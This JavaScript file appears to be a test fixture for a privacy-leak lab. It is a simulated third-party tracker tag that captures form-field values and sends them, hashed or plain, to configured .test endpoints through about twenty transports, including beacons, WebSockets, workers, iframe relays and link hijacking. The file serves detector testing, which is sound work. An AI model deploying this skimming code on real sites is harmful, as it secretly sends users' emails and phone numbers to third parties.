// Leak Lab "tracker tag". Served from https://cdn.unknown-analytics.test/tag.js
// Reads its case list from <script id="ll-cases" type="application/json"> and
// performs each leak exactly as a real tag could. Synthetic identifiers only.
(function () {
  const cfg = JSON.parse(document.getElementById('ll-cases').textContent);
  const FRAME = cfg.frame;

  async function digest(alg, s) {
    const b = await crypto.subtle.digest(alg, new TextEncoder().encode(s));
    return [...new Uint8Array(b)].map(x => x.toString(16).padStart(2, '0')).join('');
  }
  const md5 = (s) => { // tiny MD5 (public-domain style implementation) – WebCrypto has no MD5
    function r(n, c) { return (n << c) | (n >>> (32 - c)); }
    const k = [], sft = [7,12,17,22,7,12,17,22,7,12,17,22,7,12,17,22,5,9,14,20,5,9,14,20,5,9,14,20,5,9,14,20,4,11,16,23,4,11,16,23,4,11,16,23,4,11,16,23,6,10,15,21,6,10,15,21,6,10,15,21,6,10,15,21];
    for (let i = 0; i < 64; i++) k[i] = Math.floor(Math.abs(Math.sin(i + 1)) * 2 ** 32) | 0;
    const bytes = [...new TextEncoder().encode(s)]; const bl = bytes.length * 8;
    bytes.push(0x80); while (bytes.length % 64 !== 56) bytes.push(0);
    for (let i = 0; i < 8; i++) bytes.push(i < 4 ? (bl >>> (8 * i)) & 0xff : 0);
    let [a0, b0, c0, d0] = [0x67452301, 0xefcdab89 | 0, 0x98badcfe | 0, 0x10325476];
    for (let o = 0; o < bytes.length; o += 64) {
      const m = []; for (let i = 0; i < 16; i++) m[i] = bytes[o + 4*i] | bytes[o + 4*i + 1] << 8 | bytes[o + 4*i + 2] << 16 | bytes[o + 4*i + 3] << 24;
      let [a, b, c, d] = [a0, b0, c0, d0];
      for (let i = 0; i < 64; i++) {
        let f, g;
        if (i < 16) { f = (b & c) | (~b & d); g = i; } else if (i < 32) { f = (d & b) | (~d & c); g = (5*i + 1) % 16; }
        else if (i < 48) { f = b ^ c ^ d; g = (3*i + 5) % 16; } else { f = c ^ (b | ~d); g = (7*i) % 16; }
        const t = d; d = c; c = b; b = (b + r((a + f + k[i] + m[g]) | 0, sft[i])) | 0; a = t;
      }
      a0 = (a0 + a) | 0; b0 = (b0 + b) | 0; c0 = (c0 + c) | 0; d0 = (d0 + d) | 0;
    }
    return [a0, b0, c0, d0].map(x => [0,1,2,3].map(i => ((x >>> (8*i)) & 0xff).toString(16).padStart(2, '0')).join('')).join('');
  };
  const phoneIntl = (v) => { const d = v.replace(/\D/g, ''); return d.length === 10 ? '1' + d : d; };

  async function encode(kind, v) {
    switch (kind) {
      case 'plain': return v;
      case 'lower': return v.trim().toLowerCase();
      case 'sha256': return digest('SHA-256', v.trim().toLowerCase());
      case 'sha1': return digest('SHA-1', v.trim().toLowerCase());
      case 'md5': return md5(v.trim().toLowerCase());
      case 'b64': return btoa(v);
      case 'digits': return phoneIntl(v);
      case 'e164-sha256': return digest('SHA-256', '+' + phoneIntl(v));
      case 'hmac-sha256': {
        const key = await crypto.subtle.importKey('raw', new TextEncoder().encode('ll-key'), { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']);
        const s = await crypto.subtle.sign('HMAC', key, new TextEncoder().encode(v.trim().toLowerCase()));
        return [...new Uint8Array(s)].map(x => x.toString(16).padStart(2, '0')).join('');
      }
    }
    throw new Error('encode ' + kind);
  }

  function urlFor(c, enc) {
    const u = new URL(c.url);
    u.searchParams.set(c.param, enc);
    return u.toString();
  }

  function sendSync(c, value) {           // only for plain encodings: no await anywhere
    new Image().src = urlFor(c, value);
  }

  async function send(c, value) {
    const enc = await encode(c.encode, value);
    const n = c.repeat || 1;
    for (let i = 0; i < n; i++) {
      const json = JSON.stringify({ [c.param]: enc, i });
      switch (c.transport) {
        case 'fetch-json': fetch(c.url, { method: 'POST', mode: 'no-cors', body: c.param === 'email' ? new URLSearchParams({ email: enc }) : json }); break;
        case 'fetch-header': fetch(c.url, { method: 'POST', mode: 'cors', headers: { [c.param]: enc } }).catch(() => {}); break;
        case 'fetch-keepalive': fetch(c.url, { method: 'POST', mode: 'no-cors', keepalive: true, body: json }); break;
        case 'xhr': { const x = new XMLHttpRequest(); x.open('POST', c.url); x.send(json); break; }
        case 'beacon': navigator.sendBeacon(urlFor(c, enc)); break;
        case 'img': new Image().src = urlFor(c, enc) + '&i=' + i; break;
        case 'beacon-blob': navigator.sendBeacon(c.url, new Blob([json], { type: 'text/plain' })); break;
        case 'fetch-blob': fetch(c.url, { method: 'POST', mode: 'no-cors', body: new Blob([json]) }); break;
        case 'fetch-formdata': { const fd = new FormData(); fd.append(c.param, enc); fetch(c.url, { method: 'POST', mode: 'no-cors', body: fd }); break; }
        case 'fetch-arraybuffer': fetch(c.url, { method: 'POST', mode: 'no-cors', body: new TextEncoder().encode(json).buffer }); break;
        case 'fetch-large': fetch(c.url, { method: 'POST', mode: 'no-cors', body: 'x'.repeat(3 * 1024 * 1024) + json }); break;
        case 'fetch-stream': fetch(c.url, { method: 'POST', duplex: 'half', mode: 'cors', body: new ReadableStream({ start(ctl) { ctl.enqueue(new TextEncoder().encode(json)); ctl.close(); } }) })
          .catch(() => {}); break;
        case 'ws': { const ws = new WebSocket(c.url); ws.onopen = () => { ws.send(json); setTimeout(() => ws.close(), 300); }; break; }
        case 'worker-fetch': {
          const w = new Worker(URL.createObjectURL(new Blob(["onmessage=e=>fetch(e.data.url,{method:'POST',mode:'no-cors',body:e.data.body})"], { type: 'text/javascript' })));
          w.postMessage({ url: c.url, body: json }); break;
        }
        default: throw new Error('transport ' + c.transport);
      }
    }
  }

  function field(sel) { return document.querySelector(sel); }

  for (const c of cfg.cases) {
    if (c.transport === 'postmessage-to-frame') {
      if (FRAME === 'main') {
        field(c.field).addEventListener('blur', () => {
          const f = document.querySelector('iframe[data-key="ad"]');
          f.contentWindow.postMessage({ caseId: c.id, value: field(c.field).value }, '*');
        });
      } else if (FRAME === 'ad') {
        window.addEventListener('message', (e) => {
          if (e.data && e.data.caseId === c.id) new Image().src = urlFor(c, e.data.value);
        });
      }
      continue;
    }
    if ((c.frame || 'main') !== FRAME || !c.trigger) continue;
    const [ev, sel] = c.trigger.split(':');
    if (ev === 'blur' && c.transport === 'script-nav') { field(sel).addEventListener('blur', () => { const v = field(c.field).value; setTimeout(() => { location.href = urlFor(c, v); }, 300); }); continue; }
    if (ev === 'mousedown' && c.transport === 'link-hijack') { field(sel).addEventListener('mousedown', () => { field(sel).href = urlFor(c, field(c.field).value); }, true); continue; }
    if (ev === 'blur') field(sel).addEventListener('blur', () => send(c, field(c.field).value));
    if (ev === 'input') {
      field(sel).addEventListener('input', () => {
        const v = field(c.field).value;
        if (!v.includes('@') && c.encode === 'plain') return;   // wait for a complete value
        if (c.transport === 'img-sync') sendSync(c, v);
        if (c.transport === 'copy-clear-send') { field(c.field).value = ''; setTimeout(() => sendSync(c, v), 0); }
      });
    }
    if (ev === 'submit') {
      field(sel).addEventListener('submit', () => {
        const v = field(c.field).value;
        if (c.dest === 'ACTION-REPLAY') setTimeout(() => send(c, v), c.delayMs || 1000);
        else send(c, v);
      });
    }
  }
})();
